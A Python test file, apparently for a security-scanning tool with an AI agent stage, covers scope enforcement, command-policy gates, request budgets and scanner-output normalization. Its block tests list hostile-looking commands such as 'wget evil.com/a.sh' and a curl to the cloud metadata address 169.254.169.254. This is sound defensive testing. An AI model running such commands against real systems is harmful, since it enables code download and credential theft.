        scope_engine=_Scope(), scope_fingerprint="scope-fingerprint",
        page_size=2, max_results=10,
    ))
    assert result["complete"] is False
    assert result["pagination_supported"] is False
    assert result["error_code"] == "pagination_not_supported"


def test_proxy_service_detects_cursor_repetition_and_bounds_collection():
    client = _PagedClient({
        "offset:0": {"requests": [_row("r1")], "next_cursor": "c1", "has_more": True},
        "c1": {"requests": [_row("r2")], "next_cursor": "c1", "has_more": True},
    })
    service = ProxyService(client, workspace=_Workspace())
    result = asyncio.run(service.list_requests_paginated(
        scope_engine=_Scope(), scope_fingerprint="scope-fingerprint",
        page_size=1, max_results=10,
    ))
    assert result["complete"] is False
    assert result["error_code"] == "repeated_cursor"
    assert len(result["requests"]) == 2


def test_proxy_service_rejects_stale_scope_fingerprint_before_history_read():
    service = ProxyService(_LegacyClient(), workspace=_Workspace())
    try:
        asyncio.run(service.list_requests_paginated(
            scope_engine=_Scope(), scope_fingerprint="stale",
        ))
    except PermissionError:
        pass
    else:
        raise AssertionError("stale scope fingerprint was accepted")


# ============================================================================
# Merged from legacy tests/test_34_safety_invariants_output_normalization.py
# ============================================================================
# ==========================================================================
# Source section 1/1: test_safety_invariants__scanner_output_normalization.py
# ==========================================================================
# ============================================================================
# merged from test_safety_invariants.py
# ============================================================================
"""Combined tests from: test_safety_invariants.py, test_engine_safety.py."""

import builtins  # noqa: E402
import symtable  # noqa: E402
from pathlib import Path  # noqa: E402

import pytest as pytest__34_safety_invariants_outpu  # noqa: E402
import yaml  # noqa: E402
from security_analyzer.governance.action_policy import ActionPolicy  # noqa: E402

from security_analyzer.agent_engine.core import command_policy as cp  # noqa: E402
from security_analyzer.agents.stage import run_ai_agent_investigation  # noqa: E402
from security_analyzer.core.coverage_tracker import CoverageTracker  # noqa: E402
from security_analyzer.core.easy_config import resolve_ai  # noqa: E402
from security_analyzer.core.exceptions import ScopeViolationError  # noqa: E402
from security_analyzer.core.orchestrator import PipelineOrchestrator  # noqa: E402
from security_analyzer.core.resource_governor import ResourceGovernor, ResourceLimitExceeded  # noqa: E402
from security_analyzer.core.scope_engine import ScopeEngine, ScopePolicy  # noqa: E402
from security_analyzer.core.stage_registry import StageDefinition, StageStatus  # noqa: E402

# ----------------------------------------------------------------------------
# Merged from test_safety_invariants.py
# Regression tests for scope and default-safe scan configuration.
# ----------------------------------------------------------------------------


@pytest__34_safety_invariants_outpu.fixture
def scope_engine() -> ScopeEngine:
    return ScopeEngine(
        ScopePolicy(
            allowed_domains=["example.com"],
            allowed_schemes=["http", "https"],
            allowed_ports=[80, 443],
            excluded_paths=["/logout"],
            allow_private_ips=False,
        )
    )


@pytest__34_safety_invariants_outpu.mark.parametrize(
    "url",
    [
        "https://evil.com/",
        "https://example.com.evil.com/",
        "http://127.0.0.1/",
        "http://169.254.169.254/",
        "http://10.0.0.5/",
        "https://example.com:8443/",
        "ftp://example.com/",
        "https://example.com/logout",
        "https://example.com/LOGOUT",
        "https://example.com/logout;x=1",
    ],
)
def test_out_of_scope_urls_are_refused(scope_engine: ScopeEngine, url: str) -> None:
    assert not scope_engine.evaluate_url(url).allowed


def test_authorized_url_is_accepted_without_dns_lookup(scope_engine: ScopeEngine) -> None:
    decision = scope_engine.evaluate_url("https://example.com/api", check_dns=False)
    assert decision.allowed


def test_pipeline_ai_stage_skips_when_no_llm_key(
    monkeypatch: pytest__34_safety_invariants_outpu.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.delenv("RIFTAVYR_LLM_API_KEY", raising=False)
    assert resolve_ai({})[0] is None
    workspace = WorkspaceManager(project_root=tmp_path, output_root_name="output")
    workspace.init_scan("https://example.com", scan_id="no-llm")
    policy = ScopePolicy(allowed_domains=["example.com"])
    orchestrator = PipelineOrchestrator(
        target="https://example.com",
        workspace=workspace,
        scope_engine=ScopeEngine(policy),
        coverage=CoverageTracker(workspace),
        config={"agent_engine": {"enabled": False}, "limits": {}},
        definitions=(StageDefinition("ai_agent_investigation", "AI investigation", "test"),),
    )
    orchestrator.register_runner("ai_agent_investigation", run_ai_agent_investigation)
    orchestrator.run(only_stages={"ai_agent_investigation"})
    assert orchestrator.state["stages"]["ai_agent_investigation"]["status"] == StageStatus.SKIPPED


def test_state_changing_probes_are_off_by_default() -> None:
    config = yaml.safe_load(Path("config/settings.yaml").read_text(encoding="utf-8"))
    assert config["deep_checks"]["allow_state_changing_probes"] is False


# ----------------------------------------------------------------------------
# Merged from test_engine_safety.py

_SOURCE_ROOT = Path(__file__).resolve().parents[1] / "src" / "security_analyzer"
_SYMTABLE_PSEUDONAMES = {
    "__file__", "__name__", "__doc__", "__builtins__", "__spec__",
    "__class__", "__path__", "__package__", "__conditional_annotations__",
}


def _undefined_globals(path: Path) -> set[str]:
    source = path.read_text(encoding="utf-8")
    top = symtable.symtable(source, str(path), "exec")
    module_bindings = {
        symbol.get_name()
        for symbol in top.get_symbols()
        if symbol.is_assigned() or symbol.is_imported() or symbol.is_namespace()
    }
    missing: set[str] = set()

    def walk(table: symtable.SymbolTable) -> None:
        for symbol in table.get_symbols():
            name = symbol.get_name()
            if (
                not symbol.is_referenced()
                or hasattr(builtins, name)
                or name in _SYMTABLE_PSEUDONAMES
                or name in module_bindings
            ):
                continue
            if table is top or (symbol.is_global() and not symbol.is_assigned()):
                missing.add(name)
        for child in table.get_children():
            walk(child)

    walk(top)
    return missing


def test_no_undefined_global_names_in_source() -> None:
    problems = {}
    for path in _SOURCE_ROOT.rglob("*.py"):
        source = path.read_text(encoding="utf-8")
        if "import *" in source:
            continue
        missing = _undefined_globals(path)
        if missing:
            problems[str(path.relative_to(_SOURCE_ROOT))] = sorted(missing)
    assert not problems, f"undefined names: {problems}"
# ----------------------------------------------------------------------------


ROOT = Path(__file__).resolve().parents[1]
ENGINE = ScopeEngine(ScopePolicy(allowed_domains=["app.test"], include_subdomains=False))
POLICY = ActionPolicy.from_file(ROOT / "config" / "permissions.yaml")


def req(url: str) -> str:
    return ENGINE.enforce_url(url, check_dns=False)


@pytest__34_safety_invariants_outpu.mark.parametrize(
    "cmd",
    [
        "curl https://app.test/api",
        "python exploit.py",
        "curl localhost:8080/h",
        "cat /workspace/notes.txt | grep app.test",
        "ls -la /workspace",
    ],
)
def test_in_scope_commands_pass(cmd):
    cp.check_command_scope(cmd, req)


@pytest__34_safety_invariants_outpu.mark.parametrize(
    "cmd",
    [
        "curl -s https://example.org/x",
        "nmap 10.0.0.5",
        "wget evil.com/a.sh",
        "curl http://169.254.169.254/latest",
        "git clone https://github.com/x/y",
    ],
)
def test_out_of_scope_commands_blocked(cmd):
    with pytest__34_safety_invariants_outpu.raises(ScopeViolationError):
        cp.check_command_scope(cmd, req)


def test_gate_allows_when_explicitly_enabled():
    assert cp.policy_gate(
        "exec_command", {"cmd": "sqlmap -u x"}, POLICY, allow_state_changing=True
    ) is None


def test_engine_proxy_respects_shared_request_budget(monkeypatch):
    from security_analyzer.agent_engine.core.limits_guard import (
        acquire,
        release,
        reset_governor,
        set_governor,
    )

    governor = ResourceGovernor({"max_total_requests": 1, "requests_per_host_per_sec": 1000})
    token = set_governor(governor)

    async def inline_thread_call(function, *args, **kwargs):
        return function(*args, **kwargs)

    monkeypatch.setattr(asyncio, "to_thread", inline_thread_call)

    async def verify_budget():
        permit = await acquire("https://app.test/api")
        release(permit)
        with pytest__34_safety_invariants_outpu.raises(ResourceLimitExceeded, match="request count"):
            await acquire("https://app.test/api")
    try:
        asyncio.run(verify_budget())
        assert governor.requests_used == 1
    finally:
        reset_governor(token)


# ============================================================================
# merged from test_scanner_output_normalization.py
# ============================================================================

from security_analyzer.runtime.tool_output import normalize_scanner_output  # noqa: E402


def test_nuclei_jsonl_is_candidate_only_and_url_query_values_are_removed():
    raw = json.dumps({
        "template-id": "exposure-test",
        "info": {"name": "Exposed resource", "severity": "high"},
        "matched-at": "https://example.test/admin?token=secret-value",
        "type": "http",
    })
    result = normalize_scanner_output("nuclei", raw, source_artifact="raw/stdout.txt")
    assert result["parse_status"] == "parsed"
    assert result["record_count"] == 1
    row = result["records"][0]
    assert row["record_type"] == "vulnerability_candidate"
    assert row["verification_status"] == "unverified"
    assert "secret-value" not in row["values"]["matched_at"]
    assert row["source_artifact"] == "raw/stdout.txt"


def test_httpx_jsonl_maps_service_observations():
    raw = "\n".join([
        json.dumps({"url": "https://example.test/", "status_code": 200, "title": "Home"}),
        json.dumps({"url": "https://api.example.test/", "status_code": 401}),
    ])
    result = normalize_scanner_output("httpx", raw)
    assert result["record_count"] == 2
    assert all(row["record_type"] == "service_observation" for row in result["records"])


def test_nmap_xml_maps_open_ports_without_claiming_vulnerability():
    raw = """<?xml version="1.0"?>
    <nmaprun><host><status state="up"/><address addr="192.0.2.10" addrtype="ipv4"/>
    <ports><port protocol="tcp" portid="443"><state state="open"/>
    <service name="https" product="nginx" version="1.2"/></port></ports></host></nmaprun>"""
    result = normalize_scanner_output("nmap", raw)
    assert result["record_count"] == 1
    row = result["records"][0]
    assert row["values"]["port"] == "443"
    assert row["values"]["service"] == "https"
    assert row["verification_status"] == "unverified"


def test_ffuf_json_expands_result_array():
    raw = json.dumps({"results": [
        {"url": "https://example.test/admin", "status": 200, "length": 123},
        {"url": "https://example.test/login", "status": 302, "length": 42},
    ]})
    result = normalize_scanner_output("ffuf", raw)
    assert result["record_count"] == 2
    assert all(row["record_type"] == "content_discovery_observation" for row in result["records"])


def test_malformed_jsonl_is_partial_and_does_not_raise():
    raw = '{"host":"api.example.test"}\nnot-json\n{"host":"www.example.test"}'
    result = normalize_scanner_output("subfinder", raw)
    assert result["parse_status"] == "partial"
    assert result["record_count"] == 2


def test_plain_scanner_output_is_preserved_as_bounded_unverified_observations():
    result = normalize_scanner_output("sqlmap", "parameter appears dynamic\nno injectable parameters found")
    assert result["parse_status"] == "unstructured"
    assert result["record_count"] == 2
    assert all(row["verification_status"] == "unverified" for row in result["records"])


def test_enumerator_normalizer_disables_preview_record_cap():
    raw = "\n".join(json.dumps({"host": f"h{i}.example.test"}) for i in range(20))
    result = normalize_scanner_output("subfinder", raw, max_records=5)
    assert result["record_count"] == 20


def test_unstructured_text_redacts_url_query_values():
    result = normalize_scanner_output(
        "sqlmap",
        "observed https://example.test/item?token=super-secret&name=alice",
    )
    message = result["records"][0]["values"]["message"]
    assert "super-secret" not in message
    assert "alice" not in message
    assert "token" in message and "name" in message
